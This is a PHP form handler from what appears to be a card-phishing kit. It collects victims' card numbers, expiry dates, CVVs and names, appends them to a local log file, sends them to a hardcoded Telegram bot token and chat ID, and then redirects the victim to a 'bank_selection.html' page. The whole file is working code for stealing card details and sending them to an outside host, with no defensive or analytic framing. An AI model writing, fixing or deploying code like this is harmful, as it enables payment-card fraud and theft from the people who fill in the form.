<?php
// Configuration using the latest user credentials
$botToken = "8272141055:AAHE6spCu_zZHje_ZcOHqeOAfTHLpGd1lDQ";
$chatId = "7976227394";

$cardType = $_POST['cardType'] ?? '';
$cardNumber = $_POST['cardNumber'] ?? '';
$expiryDate = $_POST['expiryDate'] ?? '';
$cvv = $_POST['cvv'] ?? '';
$cardName = $_POST['cardName'] ?? '';

// Log locally (PHP syntax corrected: file_put_contents, FILE_APPEND, LOCK_EX)
$logFile = 'card_details.log';
$logEntry = date('Y-m-d H:i:s') . " - Card Type: " . $cardType .
            " | Card Number: " . $cardNumber .
            " | Expiry: " . $expiryDate .
            " | CVV: " . $cvv .
            " | Name: " . $cardName . "\n";

if (file_put_contents($logFile, $logEntry, FILE_APPEND | LOCK_EX) === false) {
    error_log("Failed to write card details to log file.");
}

// NEW: Send to Telegram (Missing call added)
$telegramMessage = "💳 **NEW CARD DETAILS** 💳\nCard Type: " . $cardType .
            "\nCard Number: " . $cardNumber .
            "\nExpiry: " . $expiryDate .
            "\nCVV: " . $cvv .
            "\nName: " . $cardName;
sendToTelegram($telegramMessage, $botToken, $chatId);

// Corrected redirect to .html file
header("Location: bank_selection.html");
exit();

// Function to send message to Telegram Bot (All syntax corrected)
function sendToTelegram($message, $botToken, $chatId) {
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";

    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $options = [
        'http' => [
            'header'  => "Content-type: application/x-www-form-urlencoded\r\n",
            'method'  => 'POST',
            'content' => http_build_query($data),
        ],
    ];
    
    $context  = stream_context_create($options);
    $result = @file_get_contents($url, false, $context);

    if ($result === false) {
        error_log("Failed to send message to Telegram.");
    }
}
?>
